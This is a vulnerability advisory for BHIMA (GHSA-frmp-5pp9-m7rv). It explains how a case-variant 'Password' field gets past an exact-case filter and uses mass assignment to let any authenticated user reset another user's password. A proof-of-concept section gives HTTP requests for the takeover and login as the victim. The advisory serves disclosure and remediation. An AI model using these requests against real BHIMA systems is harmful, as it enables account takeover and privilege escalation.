---
title: "BHIMA – Case-variant password field bypasses PUT /users/:id protection"
date: 2026-11-11
draft: false
weight: 6
project: "BHIMA"
ghsa: "GHSA-frmp-5pp9-m7rv"
cve: ""
severity: "High"
vector: "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H"
cvss_version: "3.1"
disclosed: "2026-11-11"
status: "Published"
affected: "bhima >= 1.37.0, <= 1.40.0"
patched: "No known patched version at publication"
cwe: ["CWE-178", "CWE-863", "CWE-915"]
description: "An exact-case JavaScript password check plus case-insensitive SQL column resolution lets an authenticated user change another user's password through raw mass assignment on PUT /users/:id."
tags: ["BHIMA", "Mass Assignment", "Account Takeover", "Authorization Bypass"]
---

## Summary

BHIMA exposes `PUT /users/:id` to any authenticated user without enforcing the self-or-`CAN_EDIT_ROLES` authorization check used by the dedicated password-change endpoint.

The controller passes the request body directly into `UPDATE user SET ? WHERE id = ?` and attempts to protect the password field using an exact-case JavaScript property check (`data.password`). Because JavaScript property names are case-sensitive, an attacker can supply a case-variant field such as `Password`. `mysql2` preserves that identifier, while MySQL/MariaDB resolves column identifiers case-insensitively, causing the real `user.password` column to be updated.

An authenticated attacker can therefore change another user's password and subsequently authenticate as that user. If the targeted account has `CAN_EDIT_ROLES`, the attacker inherits that account's administrative capabilities.

## Technical details

### Affected endpoint

- Route: `server/config/routes.js:590`
- Controller: `server/controllers/admin/users/index.js:230-276`

The route has no administrative authorization middleware beyond the global authentication check. The global `access()` middleware only verifies that a session exists (`server/config/access.js:29-32`).

### Vulnerable password filtering

The controller obtains the raw request body and attempts to reject password modification:

```js
const data = req.body;

if (data.password) {
  throw new BadRequest(
    `You cannot change the password field with this API.`,
    `ERRORS.PROTECTED_FIELD`,
  );
}
```

Only the exact lowercase property `password` is checked. JavaScript object property names are case-sensitive, so:

```json
{ "Password": "<attacker-controlled-hash>" }
```

does not satisfy `data.password`. The `Password` property survives the filter.

### Raw mass assignment

The remaining request body is passed directly to the SQL layer:

```js
if (Object.keys(data).length !== 0) {
  transaction
    .addQuery('UPDATE user SET ? WHERE id = ?;', [data, req.params.id]);
}
```

Using the repository's installed `mysql2` 3.24.6, `{ Password: '*AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA' }` is formatted as:

```sql
UPDATE user SET `Password` = '*AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA' WHERE id = 3
```

A disposable MariaDB 10.6 instance confirmed that this modifies the lowercase `password` column.

### Authentication impact

BHIMA's password verification accepts attacker-computable Argon2 hashes and the legacy `*` + SHA1-SHA1 format. After changing the victim's password hash, the attacker can authenticate as the victim. The resulting session is populated from the victim's roles and actions, so if the victim has `CAN_EDIT_ROLES`, the attacker inherits that administrative capability.

The dedicated endpoint `PUT /users/:id/password` already implements the intended invariant: only the target user themselves, or a caller authorized with `CAN_EDIT_ROLES`, may change a user's password. The generic `PUT /users/:id` endpoint does not enforce that invariant.

### Root cause

The vulnerability is the combination of:

- Raw mass assignment into an authentication-bearing table
- An exact-case application-level password filter
- Case-insensitive database column resolution
- Missing self-or-`CAN_EDIT_ROLES` authorization on the generic update endpoint

The case variation is the bypass technique; the underlying security problem is that a security-sensitive field is reachable through an unrestricted mass-assignment sink.

Historical context: this relates to the invariant addressed by CVE-2023-0944 but is not a duplicate. Commits `2b626cf90` (introduced `UPDATE user SET ?` and the exact-case guard), `c14c1b631` / `9b93e6316` (added admin gates), `611f96749` (removed those gates), and `da8a63f8a` (protected the dedicated password route only).

## Proof of concept

Authorized testing only — use a BHIMA instance you own or are explicitly authorized to test.

```http
PUT <BASE_URL>/users/<VICTIM_USER_ID>
Content-Type: application/json
x-access-token: <ORDINARY_USER_TOKEN>

{
  "Password": "<ATTACKER_CONTROLLED_PASSWORD_HASH>"
}
```

The lowercase check does not detect `Password`; the controller formats it as:

```sql
UPDATE user SET `Password` = '<ATTACKER_CONTROLLED_PASSWORD_HASH>'
WHERE id = <VICTIM_USER_ID>;
```

Then authenticate as the target:

```http
POST <BASE_URL>/auth/login
Content-Type: application/json

{
  "username": "<VICTIM_USERNAME>",
  "password": "<ATTACKER_CHOSEN_PASSWORD>",
  "project": <PROJECT_ID>
}
```

### Verification performed

The complete HTTP exploit was not executed because a fully functioning BHIMA test environment could not be provisioned. Independently verified: the static source path from `PUT /users/:id` to `UPDATE user SET ?`, exact-case filtering, `mysql2` 3.24.6 SQL generation, MariaDB 10.6 resolution of quoted `Password` to the lowercase column, and BHIMA's accepted password hash formats. No production or third-party instance was tested.

## Impact

An authenticated BHIMA user can change the password of an arbitrary target user without the authorization required by the dedicated password-change endpoint. This allows account takeover, impersonation, access to all data and operations available to the victim, administrative escalation when the victim has `CAN_EDIT_ROLES`, denial of access to the legitimate victim, and attribution of subsequent actions to the compromised identity. Authentication is required; victim interaction is not.

## References

- [GHSA-frmp-5pp9-m7rv](https://github.com/advisories/GHSA-frmp-5pp9-m7rv)
- Related: CVE-2023-0944 (same underlying invariant, different endpoint)
